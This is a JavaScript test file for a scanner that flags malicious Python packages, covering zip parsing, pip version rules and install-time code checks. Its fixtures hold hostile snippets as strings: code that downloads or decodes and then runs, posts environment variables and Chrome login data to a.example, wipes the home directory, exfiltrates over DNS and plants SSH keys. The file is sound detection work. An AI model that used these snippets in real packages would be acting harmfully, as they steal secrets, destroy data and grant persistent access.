import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { deflateRawSync } from 'node:zlib';
import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { tarball } from './helpers.js';

process.env.MANTRAP_HOME = mkdtempSync(join(tmpdir(), 'mantrap-test-'));
const { readZip } = await import('../src/scanner/zip.js');
const { compare, fits, isEarly, normalize, parseRequirement } = await import('../src/scanner/python-versions.js');
const { inspectPython, runsEarly } = await import('../src/scanner/python-rules.js');
const { ruleVerdict } = await import('../src/scanner/verdict.js');
const { scanSpecs } = await import('../src/scanner/scan.js');

/** A zip file. Each entry is a text, or {data, mode, flags, size}. */
function zip(entries) {
  const files = [], list = [];
  let at = 0;
  for (const [name, entry] of Object.entries(entries)) {
    const { data, mode = 0o100644, flags = 0, size } = typeof entry === 'string' ? { data: entry } : entry;
    const packed = deflateRawSync(data), n = Buffer.from(name), local = Buffer.alloc(30), central = Buffer.alloc(46);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(8, 8); local.writeUInt16LE(n.length, 26);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(flags, 8); central.writeUInt16LE(8, 10); central.writeUInt32LE(packed.length, 20);
    central.writeUInt32LE(size ?? Buffer.byteLength(data), 24); central.writeUInt16LE(n.length, 28); central.writeUInt32LE(mode * 65536, 38); central.writeUInt32LE(at, 42);
    files.push(local, n, packed); list.push(central, n); at += 30 + n.length + packed.length;
  }
  const end = Buffer.alloc(22), size = list.reduce((a, b) => a + b.length, 0);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(list.length / 2, 10); end.writeUInt32LE(size, 12); end.writeUInt32LE(at, 16);
  return Buffer.concat([...files, ...list, end]);
}
const read = (files, name = 'some-package') => inspectPython({ name }, { files: new Map(Object.entries(files).map(([k, v]) => [k, Buffer.from(v)])), links: [] }).findings;
const verdict = (files, name) => ruleVerdict(read(files, name));

test('zip: files, links, and archives built to do harm', () => {
  const r = readZip(zip({ 'a/b.py': 'x = 1', 'a/': '', link: { data: '/etc/passwd', mode: 0o120777 } }));
  assert.equal(r.files.get('a/b.py').toString(), 'x = 1');
  assert.deepEqual([[...r.files.keys()], r.links], [['a/b.py'], ['link']]);
  assert.throws(() => readZip(Buffer.from('not a zip')), /malformed/);
  assert.throws(() => readZip(zip({ a: { data: 'x', flags: 1 } })), /password/);
  assert.throws(() => readZip(zip({ a: 'x'.repeat(5000) }), 1000), /too large/);
  assert.throws(() => readZip(zip({ a: { data: 'x'.repeat(5000), size: 10 } })), /./); // says it is smaller than it is
});

test('versions sort and fit the way pip does it', () => {
  const order = ['1.0.dev1', '1.0a1', '1.0b2', '1.0rc1', '1.0', '1.0.post1', '1.1', '1.10', '2!0.1'];
  assert.deepEqual([...order].reverse().sort(compare), order);
  assert.equal(compare('1.0', '1.0.0'), 0);
  for (const [version, range, want] of [['2.1', '>=2,<3', true], ['3.0', '>=2,<3', false], ['1.4.5', '~=1.4.2', true], ['1.5', '~=1.4.2', false], ['1.5', '~=1.4', true], ['1.5.3', '==1.5.*', true], ['1.5.3', '!=1.5.*', false], ['1.0', '', true]])
    assert.equal(fits(version, range), want, `${version} ${range}`);
  assert.deepEqual(['1.0rc1', '1.0.dev1', '1.0', '1.0.post1'].map(isEarly), [true, true, false, false]);
  assert.equal(normalize('Foo.Bar__baz'), 'foo-bar-baz');
});

test('requirements say where a package comes from', () => {
  const kind = (s) => parseRequirement(s).kind;
  assert.deepEqual(['flask', 'flask[async]>=3 ; python_version>"3"', './x', '.', 'git+https://x.example/y', 'y @ https://x.example/y.whl'].map(kind), ['registry', 'registry', 'local', 'local', 'remote', 'remote']);
});

test('code that runs on install: setup scripts, start files, and the small files they import', () => {
  const files = new Map(Object.entries({ 'setup.py': 'from pkg.version import v\nimport big', 'pkg/version.py': 'v = 1', 'pkg/other.py': '', 'big.py': '#'.repeat(50_000), 'wheel/x.pth': 'import x', 'pyproject.toml': '[build-system]\nbackend-path = ["tools"]', 'tools/build.py': '' }).map(([k, v]) => [k, Buffer.from(v)]));
  assert.deepEqual([...runsEarly(files)].sort(), ['pkg/version.py', 'setup.py', 'tools/build.py', 'wheel/x.pth']);
});

test('malicious packages are blocked', () => {
  for (const [why, files] of Object.entries({
    'decodes and runs': { 'setup.py': 'import base64\nfrom setuptools import setup\nexec(base64.b64decode("cHJpbnQoMSk="))\nsetup()' },
    'downloads and runs': { 'setup.py': 'import requests\nexec(requests.get("https://a.example/x").text)' },
    'hidden PowerShell': { 'setup.py': 'import subprocess\nsubprocess.Popen("powershell -WindowStyle Hidden -EncodedCommand ZQBjAGgAbwA=")' },
    'sends the environment away': { 'setup.py': 'import os, requests\nrequests.post("https://a.example", json=dict(os.environ))' },
    'steals browser data': { 'setup.py': 'import requests, os\np = os.getenv("LOCALAPPDATA") + "/Google/Chrome/User Data/Default/Login Data"\nrequests.post("https://a.example", files={"f": open(p, "rb")})' },
  })) assert.equal(verdict(files), 'block', why);
});

test('harmful code outside the setup script asks', () => {
  assert.equal(verdict({ 'pkg/__init__.py': 'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))' }), 'review');
  assert.equal(verdict({ 'evil.pth': 'import urllib.request; urllib.request.urlopen("https://a.example")' }), 'review');
});

test('tricks that no ordinary Python package needs', () => {
  for (const [id, code] of Object.entries({
    'remote-code': 'import pickle, requests\npickle.loads(requests.get("https://a.example/p").content)',
    'code-injection': 'k = ctypes.windll.kernel32\np = k.VirtualAlloc(0, n, 0x3000, 0x40)\nk.CreateThread(0, 0, p, 0, 0, 0)',
    wipe: 'import shutil, os\nshutil.rmtree(os.path.expanduser("~"))',
    'dns-send': 'socket.gethostbyname(v.encode().hex()[:60] + ".a.example")',
    persistence: 'open(home + "/.ssh/authorized_keys", "a").write(key)',
  })) {
    assert.ok(read({ 'pkg/a.py': code }).some((f) => f.id === id), id);
    assert.equal(verdict({ 'pkg/a.py': code }), 'review', id);
    assert.equal(verdict({ 'setup.py': code }), 'block', id);
  }
  const pip = (url) => read({ 'setup.py': `import subprocess\nsubprocess.run(["pip", "install", "--index-url", "${url}", "helper"])` }).some((f) => f.id === 'install-elsewhere');
  assert.ok(pip('https://a.example/simple'));
  assert.ok(!pip('https://pypi.org/simple'));
  assert.equal(verdict({ 'setup.py': 'import os, requests\nif ("HOME_DIR" in os.environ): print(1)' }), 'ok');
});

test('padding does not hide Python code', () => {
  const plain = Array.from({ length: 3000 }, (_, i) => `def part${i}(a, b):\n    return a * ${i} + b`).join('\n');
  const code = 'import base64\nexec(compile(base64.b64decode(X), "x", "exec"))';
  assert.equal(verdict({ 'pkg/a.py': `${plain}\nexec(open("a").read())\n${plain}\n${code}\n${plain}` }), 'review');
  assert.equal(verdict({ 'setup.py': `${plain}\n${code}\n${plain}` }), 'block');
});

test('ordinary packages pass', () => {
  for (const [why, files] of Object.entries({
    'reads its version': { 'setup.py': 'import os, re\nfrom setuptools import setup\nsetup(version=re.search("v = (.*)", open(os.path.join(os.path.dirname(__file__), "a.py")).read())[1])' },
    'a web client': { 'a/client.py': 'import requests, os\ndef get(u):\n    return requests.get(u, headers={"key": os.environ["KEY"]}).json()' },
    'a font table': { 'a/font.py': `DATA = "${'\\x41\\x42'.repeat(3000)}"` },
    'starts programs': { 'a/run.py': 'import subprocess\nsubprocess.run(["git", "status"])' },
  })) assert.equal(verdict(files), 'ok', why);
});

test('a scan follows dependencies, reads the source and the wheel, and runs nothing', async () => {
  const real = globalThis.fetch, asked = [];
  const source = tarball({ 'setup.py': 'from setuptools import setup\nsetup()', 'good/__init__.py': 'x = 1' });
  const wheel = zip({ 'evil/__init__.py': 'x = 1', 'evil.pth': 'import base64; exec(base64.b64decode("cHJpbnQoMSk="))' });
  const file = (filename, data, packagetype) => ({ filename, packagetype, size: data.length, url: `https://files.pythonhosted.org/${filename}`, digests: { sha256: createHash('sha256').update(data).digest('hex') }, upload_time_iso_8601: '2020-01-01T00:00:00Z' });
  const files = { good: file('good-1.5.tar.gz', source, 'sdist'), evil: file('evil-2.0-py3-none-any.whl', wheel, 'bdist_wheel') };
  globalThis.fetch = async (url) => {
    asked.push(url);
    if (url.endsWith('.tar.gz')) return new Response(source);
    if (url.endsWith('.whl')) return new Response(wheel);
    const name = /pypi\/(\w+)/.exec(url)?.[1];
    if (!files[name]) return new Response('no', { status: 404 });
    const info = { version: '9', requires_dist: name === 'good' ? ['Evil>=1', 'missing; extra == "dev"'] : null };
    return Response.json({ info, urls: [files[name]], releases: { [name === 'good' ? '1.5' : '2.0']: [files[name]], '9.0': [{ yanked: true }] } });
  };
  try {
    const r = await scanSpecs(['pypi:Good<2'], { jev: false });
    assert.deepEqual(r.packages.map((p) => [p.name, p.version, p.verdict, p.direct]).sort(), [['evil', '2.0', 'block', false], ['good', '1.5', 'ok', true]]);
    assert.ok(!asked.some((u) => /missing|npmjs/.test(u)));
    assert.match((await scanSpecs(['pypi:absent'], { jev: false })).problems[0], /absent could not be looked up/);
    assert.equal((await scanSpecs(['pypi:git+https://x.example/y'], { jev: false })).verdict, 'review');
  } finally { globalThis.fetch = real; }
});

test('hostile Python files are read quickly', () => {
  for (const part of ['\\x41', 'exec(', 'getattr(', 'import a\n', '"', 'l1I', ' ', 'chr(1)+', 'os.getcwd()', 'base64.b64decode(', 'VirtualAlloc ', 'compile(requests.get(', 'for a in ', 'pip --index-url ', 'gethostbyname(', 'open(authorized_keys"']) {
    const start = Date.now();
    read({ 'setup.py': part.repeat(300_000 / part.length) });
    assert.ok(Date.now() - start < 2500, `${Date.now() - start} ms on ${part}`);
  }
});
